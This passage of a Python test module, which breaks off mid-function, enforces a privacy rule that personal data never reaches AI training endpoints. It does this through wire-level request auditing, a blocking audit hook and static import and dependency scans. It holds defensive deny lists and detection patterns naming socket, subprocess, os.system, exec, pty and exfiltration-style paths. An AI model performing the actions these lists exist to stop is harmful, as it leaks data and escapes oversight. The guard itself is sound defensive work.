"""Guard for 3_Engineering.md §7 ("Person-data never trains a shared model silently").

Three closed-positive layers (zero product edits, zero socket binds, fictional data only):
1. Live Wire-Level Provider Payload & Redaction Contract: drives `router.build_call`,
   `provider`, `client.stream_call`, `prompts`, and `pipeline._round_prompts` through
   an in-process `http.client` wire-capture transport (zero mocks on JSON serialization).
   Shipped `make_openai_compat_call` sends its minimal 5/6-key body with `store` omitted
   and `router.PROVIDERS` holds no OpenAI host (`anthropic`, `moonshot`, `fireworks`);
   any payload setting `store` to anything other than boolean `False` fails closed.
2. CPython `sys.addaudithook` Live Hermeticity Proof (Subprocess-Isolated): runs a
   blocking `sys.addaudithook` over `packages.spine.understand.*`, `app.app`, and all
   non-test `evals/` modules, plus isolated negative witnesses.
3. Closed-Positive Outbound Surface, Dependency Lock, Schema, & Route Inventory:
   AST-pins outbound importers/dynamic imports, audits `pyproject.toml` +
   `road/requirements.txt`, `db/migrations/*.sql`, and all routes on `app.app`.
"""
from __future__ import annotations

import ast, datetime, http.client, io, json, os, pathlib, re, subprocess, sys
import tempfile, textwrap, tomllib, unittest
from unittest import mock
from urllib.parse import urlsplit

from fastapi import APIRouter
from fastapi import routing as fastapi_routing
from fastapi.exceptions import RequestValidationError, WebSocketRequestValidationError
from packaging.requirements import InvalidRequirement, Requirement
from starlette.exceptions import HTTPException as StarletteHTTPException
from starlette.middleware import Middleware
from starlette import routing as starlette_routing
from starlette.routing import WebSocketRoute

REPO = pathlib.Path(__file__).resolve().parents[3]
if str(REPO) not in sys.path:
    sys.path.insert(0, str(REPO))

from packages.spine import pii  # noqa: E402
from packages.spine.api.app import app as spine_app  # noqa: E402
from packages.spine.api.ask_door import DoorPolicy  # noqa: E402
from packages.spine.api.body_limit import RequestBodyLimitMiddleware  # noqa: E402
from packages.spine.understand import (  # noqa: E402
    client as u_client, contracts as u_contracts, pipeline as u_pipeline,
    prompts as u_prompts, router as u_router,
)
from packages.spine.understand.runs import Prompt  # noqa: E402

FICTIONAL_EMAIL, FICTIONAL_PHONE, FICTIONAL_TOKEN = (
    "alice@example.edu", "+12015550142", "fictional-sandbox-token",
)

# ── Layer 1: Closed-positive wire-level capture & auditor ─────────────────────

ALLOWED_PROVIDER_SPECS = {
    "anthropic": ("api.anthropic.com", 443, "/v1/messages", "anthropic", "ANTHROPIC_API_KEY"),
    "moonshot": ("api.moonshot.ai", 443, "/v1/chat/completions", "openai_compat", "MOONSHOT_API_KEY"),
    "fireworks": ("api.fireworks.ai", 443, "/inference/v1/chat/completions", "openai_compat", "FIREWORKS_API_KEY"),
}
ALLOWED_PROVIDER_PATHS_BY_WIRE = {
    w: frozenset(spec[2] for spec in ALLOWED_PROVIDER_SPECS.values() if spec[3] == w)
    for w in ("anthropic", "openai_compat")
}
ALLOWED_WIRE_HOSTS_BY_WIRE = {
    w: frozenset(
        {spec[0] for spec in ALLOWED_PROVIDER_SPECS.values() if spec[3] == w}
        | {f"{spec[0]}:{spec[1]}" for spec in ALLOWED_PROVIDER_SPECS.values() if spec[3] == w}
    )
    for w in ("anthropic", "openai_compat")
}
_HTTP_HEADER_NAME_RE = re.compile(r"\A[!#$%&'*+\-.^_`|~0-9A-Za-z]+\Z")
FORBIDDEN_PATH_FRAGMENTS = (
    "/fine_tuning", "/fine-tuning", "/finetun", "/files", "/batches",
    "/uploads", "/tunings", "/evals", "/training", "/datasets",
)
ALLOWED_WIRE_HEADERS = {
    "anthropic": frozenset({"host", "accept-encoding", "content-length", "content-type", "accept", "x-api-key", "anthropic-version"}),
    "openai_compat": frozenset({"host", "accept-encoding", "content-length", "content-type", "accept", "authorization"}),
}
ALLOWED_TOP_BODY_KEYS = {
    "anthropic": frozenset({"model", "max_tokens", "stream", "messages", "system"}),
    "openai_compat": frozenset({"model", "max_completion_tokens", "stream", "stream_options", "messages", "reasoning_effort", "store"}),
}
REQUIRED_TOP_BODY_KEYS = {
    "anthropic": frozenset({"model", "max_tokens", "stream", "messages"}),
    "openai_compat": frozenset({"model", "max_completion_tokens", "stream", "stream_options", "messages"}),
}
FORBIDDEN_KEY_TOKENS = (
    "train", "fine_tune", "finetune", "allow_training", "opt_in", "data_retention",
    "eval_logging", "feedback", "save_history", "telemetry", "dataset", "hyperparameter",
)
FORBIDDEN_HEADER_TOKENS = (
    "training", "train", "opt-in", "opt_in", "retention", "telemetry", "feedback", "eval-log", "fine-tune",
)


def _sse_http_response(frames: list[dict], *, tail: bytes = b"") -> bytes:
    body = b"".join(b"data: " + json.dumps(f).encode("utf-8") + b"\n\n" for f in frames) + tail
    return b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\n" + body


def _anthropic_sse_response(payload_obj: dict, model_name: str) -> bytes:
    return _sse_http_response([
        {"type": "message_start", "message": {"model": model_name, "usage": {"input_tokens": 17, "output_tokens": 1}}},
        {"type": "content_block_delta", "delta": {"type": "text_delta", "text": json.dumps(payload_obj)}},
        {"type": "message_delta", "delta": {"stop_reason": "end_turn"}, "usage": {"output_tokens": 11}}, {"type": "message_stop"},
    ])


def _openai_sse_response(payload_obj: dict, model_name: str) -> bytes:
    return _sse_http_response([
        {"model": model_name, "choices": [{"delta": {"content": json.dumps(payload_obj)}}]},
        {"model": model_name, "usage": {"prompt_tokens": 19, "completion_tokens": 13}},
    ], tail=b"data: [DONE]\n\n")


class _InProcessWireSocket:
    def __init__(self, response_bytes: bytes, sink: list, host: str, port: int):
        self._written, self._response, self._sink, self._host, self._port = bytearray(), response_bytes, sink, host, port
    def settimeout(self, _timeout: float | None) -> None: pass
    def shutdown(self, _how: int) -> None: pass
    def close(self) -> None: pass
    def sendall(self, data: bytes | bytearray | memoryview) -> None: self._written.extend(data)
    def send(self, data: bytes | bytearray | memoryview) -> int:
        self._written.extend(data)
        return len(data)
    def makefile(self, _mode: str = "rb", *_args, **_kwargs) -> io.BytesIO:
        self._sink.append((self._host, self._port, bytes(self._written)))
        return io.BytesIO(self._response)


def _make_capture_conn_cls(response_bytes: bytes, sink: list):
    class _WireCaptureConnection(http.client.HTTPConnection):
        def connect(self) -> None:
            self.sock = _InProcessWireSocket(response_bytes, sink, self.host, self.port)
    return _WireCaptureConnection


def parse_raw_http_request(raw_bytes: bytes) -> dict:
    head_bytes, sep, body_bytes = raw_bytes.partition(b"\r\n\r\n")
    if not sep:
        raise ValueError("raw wire bytes missing HTTP header terminator")
    lines = head_bytes.decode("iso-8859-1").split("\r\n")
    for line in lines:
        if "\r" in line or "\n" in line:
            raise ValueError(f"bare CR/LF smuggling in HTTP head: {line!r}")
    parts = lines[0].split(" ")
    if len(parts) != 3 or parts[2] != "HTTP/1.1":
        raise ValueError(f"malformed HTTP request line: {lines[0]!r}")
    headers = []
    for line in lines[1:]:
        name, colon, value = line.partition(":")
        if not colon or not _HTTP_HEADER_NAME_RE.match(name):
            raise ValueError(f"malformed HTTP header line: {line!r}")
        headers.append((name.lower(), re.sub(r"^[ \t]+", "", value)))
    split = urlsplit(parts[1])
    return {"method": parts[0], "target": parts[1], "path": split.path, "query": split.query, "headers": headers, "body_bytes": body_bytes}


def audit_wire_request(raw_bytes: bytes, *, wire: str) -> list[str]:
    """Closed-positive auditor over raw HTTP/1.1 provider wire bytes."""
    violations: list[str] = []
    try:
        req = parse_raw_http_request(raw_bytes)
    except ValueError as exc:
        return [f"malformed HTTP wire request: {exc}"]
    if req["method"] != "POST":
        violations.append(f"non-POST method: {req['method']}")
    if req["target"] != req["path"]:
        violations.append(f"request target must equal bare path (no scheme/host/query/fragment): {req['target']!r}")
    if req["query"]:
        violations.append(f"unexpected query string on provider wire: {req['query']}")
    path_lower = req["path"].lower()
    violations.extend(f"forbidden training/upload/eval path: {req['path']}" for frag in FORBIDDEN_PATH_FRAGMENTS if frag in path_lower)
    if req["path"] not in ALLOWED_PROVIDER_PATHS_BY_WIRE[wire]:
        violations.append(f"unallowlisted provider path for {wire}: {req['path']}")

    allowed_headers = ALLOWED_WIRE_HEADERS[wire]
    seen_headers: dict[str, str] = {}
    for name, value in req["headers"]:
        if name in seen_headers:
            violations.append(f"duplicate wire header: {name}")
        seen_headers[name] = value
        for tok in FORBIDDEN_HEADER_TOKENS:
            if tok in name or (name not in {"authorization", "x-api-key"} and tok in value.lower()):
                violations.append(f"forbidden training/telemetry header: {name}")
        if name not in {"authorization", "x-api-key"}:
            hdr_pii = pii.non_fictional_pii(value)
            if hdr_pii:
                violations.append(f"unredacted non-fictional PII in wire header {name}: {hdr_pii}")
        if name not in allowed_headers:
            violations.append(f"unallowlisted wire header for {wire}: {name}")
        if name == "content-length" and value != str(len(req["body_bytes"])):
            violations.append(f"content-length mismatch: {value!r} != {len(req['body_bytes'])}")
    if "content-length" not in seen_headers:
        violations.append("missing required content-length header")
    host_hdr = seen_headers.get("host")
    if host_hdr is None or host_hdr.lower() not in ALLOWED_WIRE_HOSTS_BY_WIRE[wire]:
        violations.append(f"unallowlisted or missing wire host header for {wire}: {host_hdr!r}")
    if seen_headers.get("content-type") != "application/json":
        violations.append(f"content-type must be 'application/json', got {seen_headers.get('content-type')!r}")
    if seen_headers.get("accept") != "text/event-stream":
        violations.append(f"accept must be 'text/event-stream', got {seen_headers.get('accept')!r}")

    def _strict_pairs(pairs: list[tuple[str, object]]) -> dict:
        obj: dict = {}
        for k, v in pairs:
            if k in obj:
                raise ValueError(f"duplicate JSON key: {k!r}")
            obj[k] = v
        return obj

    def _reject_const(const: str) -> None:
        raise ValueError(f"non-standard JSON constant: {const!r}")

    try:
        body_text = req["body_bytes"].decode("utf-8")
        body = json.loads(body_text, object_pairs_hook=_strict_pairs, parse_constant=_reject_const)
    except (UnicodeDecodeError, json.JSONDecodeError, ValueError) as exc:
        return violations + [f"wire body is not strict UTF-8 JSON: {type(exc).__name__}: {exc}"]
    if not isinstance(body, dict):
        return violations + ["wire JSON body must be an object"]
    pii_kinds = pii.non_fictional_pii(body_text)
    if pii_kinds:
        violations.append(f"unredacted non-fictional PII on wire: {pii_kinds}")

    top_keys = set(body.keys())
    if REQUIRED_TOP_BODY_KEYS[wire] - top_keys:
        violations.append(f"missing required {wire} wire keys: {sorted(REQUIRED_TOP_BODY_KEYS[wire] - top_keys)}")
    if top_keys - ALLOWED_TOP_BODY_KEYS[wire]:
        violations.append(f"unallowlisted top-level {wire} wire keys: {sorted(top_keys - ALLOWED_TOP_BODY_KEYS[wire])}")
    if not isinstance(body.get("model"), str) or not body.get("model"):
        violations.append(f"model must be a non-empty string, got {body.get('model')!r}")
    if body.get("stream") is not True:
        violations.append(f"stream must be boolean True, got {body.get('stream')!r}")
    if "system" in body and not isinstance(body["system"], str):
        violations.append(f"system must be a string, got {type(body['system']).__name__}")
    if "reasoning_effort" in body and (not isinstance(body["reasoning_effort"], str) or not body["reasoning_effort"]):
        violations.append(f"reasoning_effort must be a non-empty string, got {body['reasoning_effort']!r}")
    if wire == "anthropic":
        if type(body.get("max_tokens")) is not int or body["max_tokens"] <= 0:
            violations.append(f"max_tokens must be a positive int, got {body.get('max_tokens')!r}")
    if wire == "openai_compat":
        if type(body.get("max_completion_tokens")) is not int or body["max_completion_tokens"] <= 0:
            violations.append(f"max_completion_tokens must be a positive int, got {body.get('max_completion_tokens')!r}")
        if "store" in body and body["store"] is not False:
            violations.append(f"openai_compat store flag must be False when present, got {body['store']!r}")
        if body.get("stream_options") != {"include_usage": True}:
            violations.append(f"unexpected stream_options: {body.get('stream_options')!r}")

    def _walk_json(node, prefix: str) -> None:
        if isinstance(node, dict):
            for k, v in node.items():
                kl, loc = str(k).lower(), f"{prefix}.{k}" if prefix else str(k)
                key_pii = pii.non_fictional_pii(str(k))
                if key_pii:
                    violations.append(f"unredacted non-fictional PII in JSON key at {loc}: {key_pii}")
                if kl == "store" and v is not False:
                    violations.append(f"forbidden store flag at {loc}={v!r}")
                violations.extend(f"forbidden training/telemetry key at {loc}" for tok in FORBIDDEN_KEY_TOKENS if tok in kl)
                _walk_json(v, loc)
        elif isinstance(node, list):
            for idx, item in enumerate(node):
                _walk_json(item, f"{prefix}[{idx}]")
        elif isinstance(node, str):
            decoded_pii = pii.non_fictional_pii(node)
            if decoded_pii:
                violations.append(f"unredacted non-fictional PII in decoded JSON at {prefix or '<root>'}: {decoded_pii}")

    _walk_json(body, "")
    messages = body.get("messages")
    if not isinstance(messages, list) or not messages:
        violations.append("messages must be a non-empty list")
    else:
        for idx, msg in enumerate(messages):
            if (
                not isinstance(msg, dict)
                or set(msg.keys()) != {"role", "content"}
                or msg.get("role") not in {"system", "user"}
                or not isinstance(msg.get("content"), str)
            ):
                violations.append(f"messages[{idx}] has unexpected shape, role, or non-str content")
    return violations


# ── Layer 2: Subprocess-isolated CPython sys.addaudithook harness ─────────────

_AUDIT_HARNESS = textwrap.dedent("""\
    import ctypes, ctypes.util, json, os, sys
    WRITE_FLAGS = os.O_WRONLY | os.O_RDWR | os.O_CREAT | os.O_TRUNC | os.O_APPEND
    BLOCKED = frozenset({
        "socket.connect", "socket.sendto", "socket.sendmsg", "socket.sendmsg_afalg",
        "socket.bind", "socket.getaddrinfo", "socket.gethostbyname", "socket.gethostbyname_ex",
        "socket.gethostbyaddr", "socket.getnameinfo", "http.client.connect", "urllib.Request",
        "sqlite3.connect", "subprocess.Popen", "os.system", "os.posix_spawn", "os.exec",
        "os.fork", "os.forkpty", "os.mkdir", "os.rmdir", "os.chmod", "os.symlink", "os.link",
        "os.mkfifo", "os.mknod", "os.replace", "os.rename", "os.remove", "os.unlink",
        "os.truncate", "shutil.copyfile", "shutil.move", "shutil.rmtree",
        "ctypes.dlopen", "ctypes.dlsym", "webbrowser.open",
    })
    BLOCKED_PREFIXES = ("os.posix_spawn", "os.exec", "os.spawn", "subprocess.", "ctypes.dl", "webbrowser.")
    BLOCKED_IMPORT_EXACT = frozenset({
        "_posixsubprocess", "_ctypes", "posix", "_frozen_importlib", "_frozen_importlib_external",
        "http.server", "logging.handlers", "logging.config",
    })
    BLOCKED_IMPORT_ROOTS = frozenset({
        "httpcore", "pty", "webbrowser", "xmlrpc", "smtplib", "ftplib", "poplib", "imaplib",
        "runpy", "code", "zipimport", "pydoc", "cProfile", "timeit", "socketserver",
        "multiprocessing", "requests", "aiohttp", "urllib3", "openai", "anthropic", "google",
        "boto3", "torch", "tensorflow", "jax", "wandb", "mlflow", "posthog", "sentry_sdk",
        "opentelemetry", "langfuse", "litellm", "cohere", "ensurepip", "pip", "venv",
    })
    STRICT_IMPORT_EXTRA = frozenset({"_socket", "_ssl", "_sqlite3", "anyio"})
    STRICT_IMPORTS = os.environ.get("AUDIT_STRICT_IMPORTS") == "1"
    violations = []

    def _audit_hook(event, args):
        hit = None
        if event in ("socket.connect", "socket.sendto", "http.client.connect"):
            raw = args[1] if len(args) > 1 else ""
            host = str(raw[0]) if isinstance(raw, tuple) and raw else str(raw)
            hit = f"{event}:{host}"
        elif event == "urllib.Request":
            hit = f"urllib.Request:{args[0] if args else ''}"
        elif event == "import":
            mod = str(args[0]) if args else ""
            root = mod.split(".", 1)[0]
            if (
                mod in BLOCKED_IMPORT_EXACT
                or root in BLOCKED_IMPORT_ROOTS
                or (STRICT_IMPORTS and (mod in STRICT_IMPORT_EXTRA or root in STRICT_IMPORT_EXTRA))
            ):
                hit = f"import:{mod}"
        elif event == "open":
            path, mode, flags = args
            if (isinstance(mode, str) and any(c in mode for c in "wax+")) or (isinstance(flags, int) and bool(flags & WRITE_FLAGS)):
                hit = f"open.write:{path}:{mode}:{flags}"
        elif event in BLOCKED or event.startswith(BLOCKED_PREFIXES):
            hit = f"{event}:{repr(args)[:120]}"
        if hit is not None:
            violations.append(hit)
            raise PermissionError(f"audit-hook-blocked:{hit}")

    sys.addaudithook(_audit_hook)
    for _mod in (os, sys.modules.get("posix")):
        if _mod is None:
            continue
        for _fn_name in ("mkfifo", "mknod"):
            if hasattr(_mod, _fn_name):
                def _make_guard(_name=_fn_name):
                    def _guarded(*a, **kw):
                        sys.audit(f"os.{_name}", a, kw)
                    return _guarded
                setattr(_mod, _fn_name, _make_guard())
    _psub = sys.modules.get("_posixsubprocess")
    if _psub is not None and hasattr(_psub, "fork_exec"):
        def _guarded_fork_exec(*a, **kw):
            sys.audit("subprocess.Popen", a, kw)
        setattr(_psub, "fork_exec", _guarded_fork_exec)
    err = None
    try: exec(compile(os.environ["AUDIT_SNIPPET"], "<audit-snippet>", "exec"), {"__name__": "__main__"})
    except BaseException as exc: err = f"{type(exc).__name__}: {exc}"
    print(json.dumps({"violations": violations, "error": err}))
""")


def _run_under_audit_hook(snippet: str, extra_env: dict[str, str] | None = None) -> dict:
    env = {**os.environ, "PYTHONPATH": str(REPO), "PYTHONDONTWRITEBYTECODE": "1", "AUDIT_SNIPPET": snippet, **(extra_env or {})}
    proc = subprocess.run([sys.executable, "-B", "-c", _AUDIT_HARNESS], cwd=str(REPO), env=env, capture_output=True, text=True, encoding="utf-8", timeout=30, check=False)
    if proc.returncode != 0:
        raise AssertionError(f"audit subprocess exited {proc.returncode}:\n{proc.stdout}\n{proc.stderr}")
    lines = [ln for ln in proc.stdout.splitlines() if ln]
    if not lines:
        raise AssertionError(f"audit subprocess emitted no JSON: {proc.stderr}")
    return json.loads(lines[-1])


# ── Layer 3: Closed-positive static/schema/dependency/route auditors ──────────

ALLOWED_SAFE_IMPORTS = frozenset({
    "__future__", "argparse", "ast", "base64", "collections", "collections.abc",
    "contextlib", "copy", "dataclasses", "datetime", "decimal", "email.message", "enum",
    "fastapi", "fastapi.exception_handlers", "fastapi.exceptions", "fastapi.responses",
    "fastapi.staticfiles", "fcntl", "fractions", "functools", "hashlib", "hmac", "html",
    "ipaddress", "json", "logging", "math", "os", "pathlib", "psycopg", "psycopg.errors",
    "psycopg.pq", "psycopg.types.json", "pydantic", "re", "secrets", "shlex", "signal",
    "starlette.concurrency", "starlette.exceptions", "stat", "statistics", "sys", "tempfile",
    "threading", "time", "types", "typing", "unicodedata", "urllib.error", "urllib.parse",
    "uuid", "zoneinfo",
})
ALLOWED_OUTBOUND_IMPORTERS: dict[str, frozenset[str]] = {
    "evals/run_evals.py": frozenset({"subprocess"}),
    "evals/statespec_shards.py": frozenset({"concurrent.futures", "road", "subprocess"}),
    "evals/tranche/adversarial_eval.py": frozenset({"http.client", "importlib"}),
    "evals/tranche/canary62.py": frozenset({"subprocess", "urllib.request"}),
    "evals/tranche/honesty.py": frozenset({"importlib.util"}),
    "evals/tranche/run_tranche.py": frozenset({"importlib.util"}),
    "packages/spine/api/app.py": frozenset({"urllib.request"}),
    "packages/spine/api/oidc.py": frozenset({"urllib.request"}),
    "packages/spine/notify/wire_transport.py": frozenset({"socket"}),
    "packages/spine/operations/alert_port.py": frozenset({"socket"}),
    "packages/spine/operations/beat_watch.py": frozenset({"sqlite3"}),
    "packages/spine/proof/tsa.py": frozenset({"shutil", "subprocess", "urllib.request"}),
    "packages/spine/proof/verify.py": frozenset({"subprocess"}),
    "packages/spine/store/anchor.py": frozenset({"subprocess"}),
    "packages/spine/triage/handoff_fake.py": frozenset({"sqlite3"}),
    "packages/spine/understand/client.py": frozenset({"http.client", "socket"}),
    "packages/spine/worker.py": frozenset({"inspect", "subprocess"}),
}
ALLOWED_DYNAMIC_IMPORTS = frozenset({("evals/tranche/adversarial_eval.py", "evals.tranche.adversarial_corpus_loader")})
ALLOWED_IMPORTLIB_UTIL_FILES = frozenset({"evals/tranche/honesty.py", "evals/tranche/run_tranche.py"})
ALLOWED_IMPORTLIB_UTIL_ATTRS = frozenset({"spec_from_file_location", "module_from_spec"})
ALLOWED_IMPORTLIB_FILES = frozenset({f for f, _ in ALLOWED_DYNAMIC_IMPORTS}) | ALLOWED_IMPORTLIB_UTIL_FILES
ALLOWED_SYS_MODULES_FILES = frozenset({"evals/tranche/honesty.py", "evals/tranche/run_tranche.py"})
ALLOWED_VARS_FILES = frozenset({"evals/tranche/run_tranche.py", "packages/spine/notify/living_candidate.py"})
ALLOWED_DUNDER_DICT_FILES = frozenset({"evals/tranche/run_tranche.py", "packages/spine/notify/send.py"})
ALLOWED_PROMPT_SYSTEM_ATTR_FILES = frozenset({
    "packages/spine/understand/pipeline.py", "packages/spine/understand/provider.py", "packages/spine/understand/runs.py",
})
ALLOWED_NON_LITERAL_GETATTR_FILES = frozenset({
    "packages/spine/notify/living_candidate.py", "packages/spine/operations/beat_watch.py",
    "packages/spine/workorder/contract.py", "packages/spine/workorder/store.py",
})
_DANGEROUS_OS_CALLS = frozenset({
    "fork", "forkpty", "fexecve", "mkfifo", "mknod", "system", "popen", "posix_spawn", "posix_spawnp",
    "execl", "execle", "execlp", "execlpe", "execv", "execve", "execvp", "execvpe",
    "spawnl", "spawnle", "spawnlp", "spawnlpe", "spawnv", "spawnve", "spawnvp", "spawnvpe",
})
_FORBIDDEN_EXEC_NAMES = frozenset({"eval", "exec", "compile", "breakpoint", "globals", "locals", "setattr", "__import__", "__builtins__"})
_FORBIDDEN_REFLECTION_ATTRS = frozenset({
    "__globals__", "__builtins__", "__subclasses__", "__dict__", "__getattribute__", "__getattr__",
    "__loader__", "__spec__", "tb_frame", "f_back", "f_builtins", "f_globals", "f_locals",
    "gi_frame", "cr_frame", "ag_frame", "_getframe", "modules", "get_referrers", "get_objects",
    "settrace", "setprofile", "meta_path", "path_hooks", "_get_command_stdout",
})
_FORBIDDEN_GETATTR_TARGETS = (
    frozenset({"__import__", "import_module", "eval", "exec", "compile", "breakpoint"})
    | _DANGEROUS_OS_CALLS
    | _FORBIDDEN_REFLECTION_ATTRS
)
_ALLOWED_PYPROJECT_TOP_KEYS = frozenset({"project", "build-system", "dependency-groups"})
_ALLOWED_BUILD_SYSTEM_KEYS = frozenset({"requires", "build-backend"})
ALLOWED_DEP_EXTRAS = frozenset({("psycopg", "binary")})
ALLOWED_DEPENDENCY_PACKAGES = frozenset({
    "annotated-doc", "annotated-types", "anyio", "asgiref", "attrs", "bcrypt", "certifi",
    "click", "croniter", "fastapi", "h11", "httpcore", "httpx", "idna", "packaging",
    "procrastinate", "psycopg", "psycopg-binary", "psycopg-pool", "pydantic", "pydantic-core",
    "python-dateutil", "starlette", "typing-extensions", "typing-inspection", "tzdata", "uvicorn",
})
FORBIDDEN_DEPENDENCY_PACKAGES = frozenset({
    "torch", "tensorflow", "jax", "transformers", "peft", "trl", "wandb", "mlflow", "posthog",
    "sentry", "sentry-sdk", "opentelemetry", "opentelemetry-api", "opentelemetry-sdk",
    "segment", "segment-analytics-python", "mixpanel", "amplitude", "openai", "anthropic",
    "google-genai", "boto3", "litellm", "langchain", "deepspeed", "accelerate", "datasets",
    "tensorboard", "comet-ml", "neptune", "datadog",
})
FORBIDDEN_DEP_PREFIXES = ("opentelemetry-", "sentry-", "tensorflow-", "torch-", "google-genai-")
_VCS_OR_URL_TOKENS = ("://", "git+", "hg+", "svn+", "bzr+", "@ http", "@ file:")
_HASH_TOKEN_RE = re.compile(r"\A--hash=sha256:[0-9a-f]{64}\Z")
ALLOWED_AI_SQL_TABLES = frozenset({"spine.ai_runs", "spine.ai_model_routing", "spine.ai_model_prices", "spine.ai_prose"})
ALLOWED_DYNAMIC_SQL_EXECUTE_MIGRATIONS = frozenset({
    "0034_the_type_gate_survives_replica_mode.sql",
    "0035_the_ri_hardening_becomes_a_law.sql",
    "0046_the_hardening_stops_naming_its_tables.sql",
    "0047_the_hardening_stops_naming_its_schema.sql",
    "0109_a_stated_line_may_not_reverse_itself.sql",
    "0129_the_hardener_names_its_catalogs.sql",
    "0135_the_hardener_rechecks_each_pending_trigger.sql",
})
FORBIDDEN_SQL_TABLE_TOKENS = (
    "train", "finetune", "fine_tune", "dataset", "telemetry",
    "model_weight", "model_export", "bulk_export", "eval_export", "feedback_export",
)
ALLOWED_API_ROUTES = frozenset({
    "/api/console/appeals", "/api/console/appeals/{appeal_id}/answer", "/api/console/appeals/{appeal_id}/take-over",
    "/api/console/assignments/{assignment_id}/acknowledge", "/api/console/assignments/{assignment_id}/acknowledge-on-behalf",
    "/api/console/assignments/{assignment_id}/reassign", "/api/console/cards/{card_id}/assign",
    "/api/console/cards/{card_id}/attest-verification", "/api/console/cards/{card_id}/audiences/{audience_idx}/discharge",
    "/api/console/cards/{card_id}/confessions", "/api/console/cards/{card_id}/contact-attempted",
    "/api/console/cards/{card_id}/corrections", "/api/console/cards/{card_id}/emergency-handoff",
    "/api/console/cards/{card_id}/evidence", "/api/console/cards/{card_id}/export",
    "/api/console/cards/{card_id}/handoff-confirmed", "/api/console/cards/{card_id}/holds",
    "/api/console/cards/{card_id}/late-disposition", "/api/console/cards/{card_id}/ledger",
    "/api/console/cards/{card_id}/ledger/as-recorded", "/api/console/cards/{card_id}/not-campus",
    "/api/console/cards/{card_id}/notices", "/api/console/cards/{card_id}/ratify",
    "/api/console/cards/{card_id}/reopen", "/api/console/cards/{card_id}/ride-back",
    "/api/console/cards/{card_id}/route", "/api/console/dispatch",
    "/api/console/emergency-handoff/artifacts", "/api/console/emergency-handoff/artifacts/{artifact_id}",
    "/api/console/emergency-handoff/artifacts/{artifact_id}/revoke", "/api/console/emergency-handoffs",
    "/api/console/emergency-handoffs/{episode_id}/claim", "/api/console/escalations",
    "/api/console/escalations/{task_id}/resolve", "/api/console/health",
    "/api/console/notices/{notice_id}/approve", "/api/console/notices/{notice_id}/instruction",
    "/api/console/notices/{notice_id}/reject", "/api/console/notices/{notice_id}/resolve",
    "/api/console/notices/{notice_id}/withdraw", "/api/console/oncall/roster",
    "/api/console/pages/manual-required", "/api/console/pages/{page_id}/acknowledge",
    "/api/console/pages/{page_id}/manual-fallback", "/api/console/quarantine",
    "/api/console/quarantine/{quarantine_id}/readmit", "/api/console/queue",
    "/api/console/record-requests", "/api/console/record-requests/floods/{flood_id}/end",
    "/api/console/record-requests/{request_id}/answer", "/api/console/record-requests/{request_id}/pass",
    "/api/console/send-posture", "/api/console/send-posture/freeze", "/api/console/send-posture/freeze/lift",
    "/api/console/send-posture/serious-event", "/api/console/send-posture/serious-event/activate",
    "/api/console/send-posture/serious-event/{mode_id}/renew", "/api/console/send-posture/serious-event/{mode_id}/stand-down",
    "/api/console/session/login", "/api/console/session/logout", "/api/console/session/oidc/callback",
    "/api/console/session/oidc/start", "/api/console/session/whoami", "/api/console/stale",
    "/api/console/stale/{task_id}/resolve", "/api/console/work-orders/{wo_id}/close",
    "/api/intake/safety-posture", "/api/reports", "/api/reports/{report_id}/deflection-rendered",
    "/ask", "/ask/report", "/ask/{token}", "/docs", "/docs/oauth2-redirect", "/healthz",
    "/n/{token}", "/n/{token}/{word}", "/openapi.json", "/r/{receipt}", "/redoc",
    "/stop-email/{token}", "/webhooks/email/events", "/webhooks/sms/inbound",
})
FORBIDDEN_ROUTE_TOKENS = (
    "train", "fine_tun", "fine-tun", "finetun", "dataset",
    "telemetry", "feedback", "bulk-export", "bulk_export", "model-export",
)


def _is_internal_repo_module(name: str) -> bool:
    return name in {"packages", "evals"} or name.startswith(("packages.", "evals."))


def scan_python_outbound_surface(source: str, rel_path: str) -> tuple[set[str], list[str]]:
    """Closed-positive AST scanner returning (non-safe imports, dynamic/reflection findings)."""
    tree, imports, dynamic_findings = ast.parse(source, filename=rel_path), set(), []
    os_aliases: set[str] = set()
    sys_aliases: set[str] = set()
    direct_importlib_call_funcs = {
        id(n.func)
        for n in ast.walk(tree)
        if isinstance(n, ast.Call)
        and isinstance(n.func, ast.Attribute)
        and isinstance(n.func.value, ast.Name)
        and n.func.value.id == "importlib"
        and n.func.attr == "import_module"
    }
    direct_getattr_call_funcs = {
        id(n.func)
        for n in ast.walk(tree)
        if isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id == "getattr"
    }
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                if a.name == "os":
                    os_aliases.add(a.asname or a.name)
                if a.name == "sys":
                    sys_aliases.add(a.asname or a.name)
                if _is_internal_repo_module(a.name):
                    continue
                if a.name not in ALLOWED_SAFE_IMPORTS:
                    imports.add(a.name)
                if a.name == "builtins" or a.name.startswith("builtins."):
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:import {a.name}")
                if a.name == "importlib" and rel_path not in ALLOWED_IMPORTLIB_FILES:
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:unallowlisted import importlib")
                if (a.name == "importlib" or a.name.startswith("importlib.")) and a.asname is not None:
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:aliased import {a.name} as {a.asname}")
                if a.name.startswith("importlib.") and not (a.name == "importlib.util" and rel_path in ALLOWED_IMPORTLIB_UTIL_FILES):
                    dynamic_findings.append(f"{rel_path}:{node.lineno}:import {a.name}")
        elif isinstance(node, ast.ImportFrom):
            mod = node.module or ""
            if node.level > 0 or _is_internal_repo_module(mod):
                continue
            if mod == "http":
                imports.update(f"http.{a.name}" for a in node.names if a.name != "HTTPStatus")
            elif mod == "urllib":
                imports.update(f"urllib.{a.name}" for a in node.names if a.name not in {"error", "parse"})
            elif mod == "logging":
                imports.update(f"logging.{a.name}" for a in node.names if a.name in {"handlers", "config", "*"})
            elif mod == "builtins" or mod.startswith("builtins."):
                imports.add(mod)
                dynamic_findings.append(f"{rel_path}:{node.lineno}:from {mod} import ...")
            elif mod == "importlib" or mod.startswith("importlib."):
                imports.add(mod)
                dynamic_findings.append(f"{rel_path}:{node.lineno}:from {mod} import ...")
            elif mod == "sys":
                for a in node.names:
                    if a.name in {"modules", "_getframe", "*"} and not (a.name == "modules" and rel_path in ALLOWED_SYS_MODULES_FILES):
                        dynamic_findings.append(f"{rel_path}:{node.lineno}:from sys import {a.name}")
            elif mod == "os":
                dynamic_findings.extend(
                    f"{rel_path}:{node.lineno}:from os import {a.name}"
                    for a in node.names if a.name == "*" or a.name in _DANGEROUS_OS_CALLS
